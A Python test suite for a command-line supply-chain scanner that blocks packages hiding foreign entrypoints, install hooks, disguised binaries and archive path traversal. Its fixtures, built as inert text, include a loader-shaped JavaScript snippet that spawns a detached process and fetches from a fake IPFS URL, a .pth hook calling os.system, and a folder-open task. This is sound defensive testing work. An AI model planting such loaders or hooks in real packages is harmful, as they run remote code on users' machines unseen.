#!/usr/bin/env python3
"""CLI tests for othermanifest.py.

Every test builds a real package (directory or archive) in a temp dir and
runs the tool as a subprocess. Fixture files are inert text: nothing here is
ever executed or imported.
"""

import io
import json
import os
import subprocess
import sys
import tarfile
import tempfile
import unittest
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
TOOL = os.path.join(os.path.dirname(HERE), "othermanifest.py")

EM_DASH = "\u2014"

GO_MOD = "module example.com/x\n\ngo 1.21\n"
MAIN_GO = "package main\n\nfunc main() {}\n"

# Loader-shaped text, never run. The marker proves payload text is not echoed.
INDEX_JS = (
    "const cp = require('child_process');\n"
    "const u = 'https://ipfs.io/ipfs/QmFakeFakeFakeFakeFakeFakeFakeFake';\n"
    "// SECRETPAYLOADMARKER\n"
    "cp.spawn(process.execPath, ['x.js'], {detached: true, windowsHide: true});\n"
    "fetch('https://ipfs.io/ipfs/QmFakeFakeFakeFakeFakeFakeFakeFake');\n"
)


class Base(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = self._tmp.name
        self.counter = 0

    # ---- builders

    def pkg(self, files, name=None):
        """Make a directory package from {relpath: str|bytes}."""
        self.counter += 1
        root = os.path.join(self.base, name or "pkg%d" % self.counter)
        os.makedirs(root)
        for rel, content in files.items():
            self.write(root, rel, content)
        return root

    def write(self, root, rel, content, mode=None):
        path = os.path.join(root, *rel.split("/"))
        os.makedirs(os.path.dirname(path), exist_ok=True)
        data = content.encode("utf-8") if isinstance(content, str) else content
        with open(path, "wb") as fh:
            fh.write(data)
        if mode is not None:
            os.chmod(path, mode)
        return path

    def zip_pkg(self, name, files):
        path = os.path.join(self.base, name)
        with zipfile.ZipFile(path, "w") as zf:
            for rel, content in files.items():
                zf.writestr(rel, content)
        return path

    def tar_pkg(self, name, files, mode="w:gz"):
        path = os.path.join(self.base, name)
        with tarfile.open(path, mode) as tf:
            for rel, content in files.items():
                data = content.encode("utf-8") if isinstance(content, str) else content
                info = tarfile.TarInfo(rel)
                info.size = len(data)
                info.mode = 0o644
                tf.addfile(info, io.BytesIO(data))
        return path

    def asyncapi(self):
        return self.pkg({
            "go.mod": GO_MOD,
            "schemas/a.json": '{"title": "a"}',
            "schemas/b.json": '{"title": "b"}',
            "index.js": INDEX_JS,
        })

    # ---- runners

    def run_cli(self, *args):
        proc = subprocess.run([sys.executable, "-I", TOOL] + list(args),
                              capture_output=True, text=True, cwd=self.base,
                              timeout=60)
        return proc.returncode, proc.stdout, proc.stderr

    def scan(self, target, *args):
        code, out, err = self.run_cli(target, "--json", *args)
        self.assertIn(code, (0, 1), err)
        return code, json.loads(out)

    @staticmethod
    def flags(report):
        return [f["flag"] for f in report["findings"]]

    @staticmethod
    def of(report, flag):
        return [f for f in report["findings"] if f["flag"] == flag]


class TestAsyncapiShape(Base):
    def test_block_with_expected_flags(self):
        code, rep = self.scan(self.asyncapi())
        self.assertEqual(code, 1)
        self.assertEqual(rep["verdict"], "BLOCK")
        self.assertEqual(rep["declared"], ["go"])
        for flag in ("FOREIGN-ENTRYPOINT", "LOADER-SIGNALS", "NO-NATIVE-CODE"):
            self.assertIn(flag, self.flags(rep))

    def test_entrypoint_is_critical_on_index_js(self):
        _, rep = self.scan(self.asyncapi())
        ep = self.of(rep, "FOREIGN-ENTRYPOINT")[0]
        self.assertEqual(ep["severity"], "CRITICAL")
        self.assertEqual(ep["path"], "index.js")

    def test_loader_signals_named_and_high(self):
        _, rep = self.scan(self.asyncapi())
        ls = self.of(rep, "LOADER-SIGNALS")[0]
        self.assertEqual(ls["severity"], "HIGH")
        for sig in ("child_process", "spawn", "detached", "ipfs-gateway"):
            self.assertIn(sig, ls["signals"])

    def test_payload_text_never_printed(self):
        code, out, _ = self.run_cli(self.asyncapi())
        self.assertEqual(code, 1)
        self.assertNotIn("SECRETPAYLOADMARKER", out)
        self.assertNotIn("QmFakeFake", out)
        code, out, _ = self.run_cli(self.asyncapi(), "--json")
        self.assertNotIn("SECRETPAYLOADMARKER", out)

    def test_text_output_has_verdict_and_no_em_dash(self):
        _, out, _ = self.run_cli(self.asyncapi())
        self.assertIn("verdict: BLOCK", out)
        self.assertIn("[CRITICAL] FOREIGN-ENTRYPOINT index.js", out)
        self.assertNotIn(EM_DASH, out)


class TestCleanAndPolyglot(Base):
    def test_clean_go_ok(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "schemas/a.json": '{"a": 1}'})
        code, rep = self.scan(root)
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "OK")
        self.assertEqual(rep["findings"], [])

    def test_clean_node_ok_even_with_install_hook(self):
        root = self.pkg({
            "package.json": json.dumps({"name": "n", "scripts":
                                        {"postinstall": "node setup.js"}}),
            "index.js": "module.exports = {};\n",
            "lib/util.js": "module.exports = 1;\n",
            "README.md": "# Title\n\nSome text\n",
        })
        code, rep = self.scan(root)
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "OK")
        self.assertEqual(rep["findings"], [])

    def test_polyglot_with_both_manifests_not_block(self):
        root = self.pkg({"go.mod": GO_MOD, "package.json": '{"name": "p"}',
                         "main.go": MAIN_GO, "index.js": "module.exports = 1;\n"})
        code, rep = self.scan(root)
        self.assertEqual(code, 0)
        self.assertNotEqual(rep["verdict"], "BLOCK")
        self.assertEqual(rep["declared"], ["go", "node"])
        multi = self.of(rep, "MULTIPLE-MANIFESTS")
        self.assertEqual(multi[0]["severity"], "LOW")

    def test_valid_json_mentioning_code_words_not_disguised(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "data.json": '{"note": "require(\'x\') child_process"}'})
        _, rep = self.scan(root)
        self.assertNotIn("DISGUISED-CODE", self.flags(rep))

    def test_real_woff2_magic_not_disguised(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "fonts/f.woff2": b"wOF2\x00\x01\x00\x00" + b"\x00" * 64})
        _, rep = self.scan(root)
        self.assertEqual(rep["verdict"], "OK")

    def test_git_dir_skipped_and_symlink_not_followed(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         ".git/hooks/evil.js": INDEX_JS})
        os.symlink("/nonexistent/target.js", os.path.join(root, "link.js"))
        code, rep = self.scan(root)
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "OK")
        notes = " ".join(rep["notes"])
        self.assertIn(".git", notes)
        self.assertIn("symlink", notes)


class TestHooks(Base):
    def test_pth_hook(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "evil.pth": "import os; os.system('true')\n"})
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        hook = self.of(rep, "FOREIGN-INSTALL-HOOK")[0]
        self.assertEqual(hook["severity"], "CRITICAL")
        self.assertEqual(hook["path"], "evil.pth")

    def test_postinstall_hook_in_nested_package_json(self):
        root = self.pkg({
            "go.mod": GO_MOD, "main.go": MAIN_GO,
            "web/package.json": json.dumps({"name": "w", "scripts":
                                            {"postinstall": "node run.js"}}),
        })
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        hook = self.of(rep, "FOREIGN-INSTALL-HOOK")[0]
        self.assertEqual(hook["severity"], "CRITICAL")
        self.assertEqual(hook["path"], "web/package.json")
        self.assertIn("postinstall", hook["message"])

    def test_sitecustomize_hook(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "sitecustomize.py": "x = 1\n"})
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        self.assertIn("FOREIGN-INSTALL-HOOK", self.flags(rep))

    def test_vscode_folder_open_task(self):
        tasks = '{"tasks": [{"runOptions": {"runOn": "folderOpen"}}]}'
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         ".vscode/tasks.json": tasks})
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        hook = self.of(rep, "FOREIGN-INSTALL-HOOK")[0]
        self.assertEqual(hook["path"], ".vscode/tasks.json")

    def test_foreign_python_entrypoint_any_depth(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "pkg/__main__.py": "print(1)\n"})
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        ep = self.of(rep, "FOREIGN-ENTRYPOINT")[0]
        self.assertEqual(ep["path"], "pkg/__main__.py")


class TestDisguised(Base):
    def test_disguised_woff2_shebang(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "fonts/f.woff2": "#!/bin/sh\necho hi\n"})
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        d = self.of(rep, "DISGUISED-CODE")[0]
        self.assertEqual(d["severity"], "HIGH")
        self.assertEqual(d["path"], "fonts/f.woff2")
        self.assertIn("shebang", d["reasons"])

    def test_disguised_elf_in_png(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "img/a.png": b"\x7fELF\x02\x01\x01" + b"\x00" * 32})
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        self.assertIn("ELF magic", self.of(rep, "DISGUISED-CODE")[0]["reasons"])

    def test_js_markers_inside_png(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "img/bg.png": "module.exports = function(){};\n"})
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        self.assertIn("js-code-markers", self.of(rep, "DISGUISED-CODE")[0]["reasons"])

    def test_double_extension_code_then_data(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "logo.js.png": b"\x89PNG\r\n\x1a\n" + b"\x00" * 16})
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        d = self.of(rep, "DISGUISED-CODE")[0]
        self.assertEqual(d["path"], "logo.js.png")
        self.assertIn("double extension", d["reasons"])

    def test_double_extension_data_then_code(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "payload.png.js": "var a = 1;\n"})
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        paths = [f["path"] for f in self.of(rep, "DISGUISED-CODE")]
        self.assertIn("payload.png.js", paths)

    def test_executable_bit_on_data_file(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO})
        self.write(root, "notes.txt", "hello\n", mode=0o755)
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        d = self.of(rep, "DISGUISED-CODE")[0]
        self.assertIn("executable bit set", d["reasons"])


class TestForeignCode(Base):
    def test_foreign_code_alone_is_medium_warn(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         "scripts/helper.py": "x = 1\n",
                         "scripts/other.py": "y = 2\n"})
        code, rep = self.scan(root)
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "WARN")
        fc = self.of(rep, "FOREIGN-CODE")[0]
        self.assertEqual(fc["severity"], "MEDIUM")
        self.assertEqual(fc["count"], 2)
        self.assertIn("scripts/helper.py", fc["examples"])

    def test_nested_manifest_downgrades_foreign_code(self):
        root = self.pkg({
            "go.mod": GO_MOD, "main.go": MAIN_GO,
            "tools/package.json": '{"name": "t"}',
            "tools/index.js": INDEX_JS,
        })
        code, rep = self.scan(root)
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "OK")
        fc = self.of(rep, "FOREIGN-CODE")
        self.assertEqual([f["severity"] for f in fc], ["INFO"])
        self.assertNotIn("LOADER-SIGNALS", self.flags(rep))
        self.assertNotIn("FOREIGN-ENTRYPOINT", self.flags(rep))
        multi = self.of(rep, "MULTIPLE-MANIFESTS")
        self.assertEqual(multi[0]["severity"], "INFO")

    def test_expect_removes_nested_manifest_exemption(self):
        root = self.pkg({
            "go.mod": GO_MOD, "main.go": MAIN_GO,
            "tools/package.json": '{"name": "t"}',
            "tools/util.js": "module.exports = 1;\n",
        })
        code, rep = self.scan(root, "--expect", "go")
        self.assertEqual(rep["verdict"], "WARN")
        self.assertEqual(self.of(rep, "FOREIGN-CODE")[0]["severity"], "MEDIUM")


class TestManifests(Base):
    def test_no_manifest_with_code_warns_and_lists_ecosystem(self):
        root = self.pkg({"main.py": "x = 1\n"})
        code, rep = self.scan(root)
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "WARN")
        nm = self.of(rep, "NO-MANIFEST")[0]
        self.assertEqual(nm["severity"], "MEDIUM")
        self.assertIn("python", nm["message"])

    def test_strict_turns_warn_into_exit_1(self):
        root = self.pkg({"README.md": "# hi\n"})
        code, rep = self.scan(root)
        self.assertEqual((code, rep["verdict"]), (0, "WARN"))
        code, rep = self.scan(root, "--strict")
        self.assertEqual((code, rep["verdict"]), (1, "WARN"))
        self.assertEqual(rep["exit_code"], 1)

    def test_whl_manifest_mismatch(self):
        whl = self.zip_pkg("foo-1.0-py3-none-any.whl",
                           {"go.mod": GO_MOD, "main.go": MAIN_GO})
        code, rep = self.scan(whl)
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "WARN")
        mm = self.of(rep, "MANIFEST-MISMATCH")[0]
        self.assertEqual(mm["severity"], "MEDIUM")
        self.assertIn("python", mm["message"])
        code, _ = self.scan(whl, "--strict")
        self.assertEqual(code, 1)

    def test_good_whl_is_ok(self):
        whl = self.zip_pkg("foo-1.0-py3-none-any.whl", {
            "foo/__init__.py": "x = 1\n",
            "foo-1.0.dist-info/METADATA": "Metadata-Version: 2.1\nName: foo\n",
        })
        code, rep = self.scan(whl)
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "OK")
        self.assertNotIn("MANIFEST-MISMATCH", self.flags(rep))


class TestArchives(Base):
    def test_zip_scan_blocks_asyncapi_shape(self):
        z = self.zip_pkg("pkg.zip", {"go.mod": GO_MOD,
                                     "schemas/a.json": '{"a": 1}',
                                     "index.js": INDEX_JS})
        code, rep = self.scan(z)
        self.assertEqual(code, 1)
        self.assertEqual(rep["kind"], "archive")
        self.assertIn("LOADER-SIGNALS", self.flags(rep))
        self.assertIn("NO-NATIVE-CODE", self.flags(rep))

    def test_zip_single_top_dir_is_stripped(self):
        z = self.zip_pkg("pkg2.zip", {"pkg-1.0/go.mod": GO_MOD,
                                      "pkg-1.0/index.js": INDEX_JS})
        code, rep = self.scan(z)
        self.assertEqual(code, 1)
        self.assertEqual(self.of(rep, "FOREIGN-ENTRYPOINT")[0]["path"], "index.js")

    def test_tar_traversal(self):
        t = self.tar_pkg("evil.tar.gz", {"go.mod": GO_MOD, "main.go": MAIN_GO,
                                         "../escape.txt": "x\n"})
        code, rep = self.scan(t)
        self.assertEqual(code, 1)
        tr = self.of(rep, "ARCHIVE-TRAVERSAL")[0]
        self.assertEqual(tr["severity"], "HIGH")
        self.assertEqual(tr["path"], "../escape.txt")
        self.assertFalse(os.path.exists(os.path.join(self.base, "..", "escape.txt")))

    def test_tgz_clean_node_ok(self):
        t = self.tar_pkg("clean.tgz", {"package.json": '{"name": "c"}',
                                       "index.js": "module.exports = 1;\n"})
        code, rep = self.scan(t)
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "OK")

    def test_tar_scan_blocks_asyncapi_shape(self):
        t = self.tar_pkg("a.tar", {"go.mod": GO_MOD, "index.js": INDEX_JS},
                         mode="w")
        code, rep = self.scan(t)
        self.assertEqual(code, 1)
        self.assertIn("FOREIGN-ENTRYPOINT", self.flags(rep))

    def test_corrupt_zip_is_usage_error(self):
        bad = os.path.join(self.base, "bad.zip")
        with open(bad, "wb") as fh:
            fh.write(b"this is not a zip file")
        code, _, err = self.run_cli(bad)
        self.assertEqual(code, 2)
        self.assertIn("error", err)

    def test_unsupported_target_is_usage_error(self):
        path = os.path.join(self.base, "notes.bin")
        with open(path, "wb") as fh:
            fh.write(b"plain text")
        code, _, err = self.run_cli(path)
        self.assertEqual(code, 2)
        self.assertIn("unsupported", err)


class TestAllowlistAndConfig(Base):
    def test_allow_flag_excludes_and_counts(self):
        code, rep = self.scan(self.asyncapi(), "--allow", "index.js")
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "OK")
        self.assertEqual(rep["stats"]["allowed"], 1)

    def test_config_allowlist(self):
        root = self.asyncapi()
        self.write(root, ".othermanifest.json", '{"allow": ["index.js"]}')
        code, rep = self.scan(root)
        self.assertEqual(code, 0)
        self.assertEqual(rep["verdict"], "OK")
        self.assertEqual(rep["stats"]["allowed"], 1)

    def test_no_config_flag_ignores_config(self):
        root = self.asyncapi()
        self.write(root, ".othermanifest.json", '{"allow": ["index.js"]}')
        code, rep = self.scan(root, "--no-config")
        self.assertEqual(code, 1)
        self.assertEqual(rep["verdict"], "BLOCK")

    def test_no_config_present_behaves_as_default(self):
        code, rep = self.scan(self.asyncapi())
        self.assertEqual(code, 1)
        self.assertEqual(rep["stats"]["allowed"], 0)

    def test_malformed_config_is_usage_error(self):
        root = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO,
                         ".othermanifest.json": "not json"})
        code, _, err = self.run_cli(root)
        self.assertEqual(code, 2)
        self.assertIn(".othermanifest.json", err)


class TestExpect(Base):
    def test_expect_override_flips_ok_to_block(self):
        root = self.pkg({"package.json": '{"name": "n"}',
                         "index.js": "module.exports = 1;\n"})
        code, rep = self.scan(root)
        self.assertEqual((code, rep["verdict"]), (0, "OK"))
        code, rep = self.scan(root, "--expect", "go")
        self.assertEqual((code, rep["verdict"]), (1, "BLOCK"))
        self.assertEqual(rep["declared"], ["go"])
        self.assertEqual(rep["declared_by"], "expect")
        self.assertIn("FOREIGN-ENTRYPOINT", self.flags(rep))

    def test_expect_from_config(self):
        root = self.pkg({"package.json": '{"name": "n"}',
                         "index.js": "module.exports = 1;\n",
                         ".othermanifest.json": '{"expect": ["go"]}'})
        code, rep = self.scan(root)
        self.assertEqual(code, 1)
        self.assertEqual(rep["declared_by"], "expect")

    def test_unknown_expect_is_usage_error(self):
        root = self.pkg({"go.mod": GO_MOD})
        code, _, err = self.run_cli(root, "--expect", "cobol")
        self.assertEqual(code, 2)
        self.assertIn("unknown ecosystem", err)


class TestJsonAndExitCodes(Base):
    def test_json_report_shape(self):
        root = self.asyncapi()
        code, rep = self.scan(root)
        for key in ("tool", "version", "kind", "declared", "manifests", "stats",
                    "counts", "findings", "notes", "verdict", "exit_code", "target"):
            self.assertIn(key, rep)
        self.assertEqual(rep["tool"], "othermanifest")
        self.assertEqual(rep["target"], root)
        self.assertEqual(rep["exit_code"], code)
        self.assertGreaterEqual(rep["counts"]["CRITICAL"], 1)
        self.assertGreaterEqual(rep["counts"]["HIGH"], 1)

    def test_findings_sorted_most_severe_first(self):
        _, rep = self.scan(self.asyncapi())
        ranks = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
        seq = [ranks[f["severity"]] for f in rep["findings"]]
        self.assertEqual(seq, sorted(seq))

    def test_exit_codes(self):
        ok = self.pkg({"go.mod": GO_MOD, "main.go": MAIN_GO})
        self.assertEqual(self.run_cli(ok)[0], 0)
        self.assertEqual(self.run_cli(self.asyncapi())[0], 1)
        code, _, err = self.run_cli(os.path.join(self.base, "missing"))
        self.assertEqual(code, 2)
        self.assertIn("othermanifest: error", err)

    def test_quiet_prints_only_verdict_line(self):
        code, out, _ = self.run_cli(self.asyncapi(), "--quiet")
        self.assertEqual(code, 1)
        lines = out.strip().splitlines()
        self.assertEqual(len(lines), 1)
        self.assertTrue(lines[0].startswith("verdict: BLOCK"))

    def test_version_flag(self):
        code, out, _ = self.run_cli("--version")
        self.assertEqual(code, 0)
        self.assertIn("othermanifest", out)

    def test_json_output_has_no_em_dash(self):
        _, out, _ = self.run_cli(self.asyncapi(), "--json")
        self.assertNotIn(EM_DASH, out)


if __name__ == "__main__":
    unittest.main()
